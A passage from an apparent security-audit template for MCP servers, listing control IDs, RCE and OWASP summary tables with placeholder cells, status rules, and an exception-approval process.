| MCP-05 | Production SDK usage | ... | ... |
| MCP-06 | Request header and body consistency | ... | ... |
| MCP-07 | Cache scope on cacheable results | ... | ... |
| MCP-08 | Client issuer validation and credential binding | ... | ... |
| MCP-09 | No secrets in form-mode elicitation | ... | ... |
| MCP-10 | Task handle entropy and per-request authorization | ... | ... |
| MCP-11 | JSON Schema `$ref` and composition bounds | ... | ... |
| MCP-12 | Static tool-poisoning indicators | ... | ... |

Use **PASS** only when the code clearly satisfies the control. Use **FAIL** when the violation is observable. Use **NEEDS INVESTIGATION** when compliance depends on deployment configuration, identity-provider state, logs, or other evidence not visible in source.

### RCE summary

| Vector | Status | Justification |
|---|---|---|
| Command injection | SAFE / AT RISK / N/A | ... |
| Dynamic code evaluation | ... | ... |
| Unsafe deserialization | ... | ... |
| Path traversal | ... | ... |
| SSTI | ... | ... |
| Dependency hijacking | ... | ... |
| SSRF | ... | ... |

### OWASP summary

| Risk | Status | Justification |
|---|---|---|
| MCP01:2025 | PASS / FAIL / NEEDS INVESTIGATION | ... |
| MCP02:2025 | ... | ... |
| MCP03:2025 | ... | ... |
| MCP04:2025 | ... | ... |
| MCP05:2025 | ... | ... |
| MCP06:2025 | ... | ... |
| MCP07:2025 | ... | ... |
| MCP08:2025 | ... | ... |
| MCP09:2025 | ... | ... |
| MCP10:2025 | ... | ... |

### Manual follow-ups
List every check that could not be resolved from source code, and name the artifact or access needed to verify it.

## Exception process
- **Document the gap.** Identify the unmet control, the exact deviation, residual risk, and any compensating controls.
- **Get explicit approval.** Route the exception through security and release approval with an owner and an expiration or review date.
- **Track and re-evaluate.** Record the approved exception with compliance results and revisit it on expiry or whenever the server, tools, traffic profile, or exposure changes.
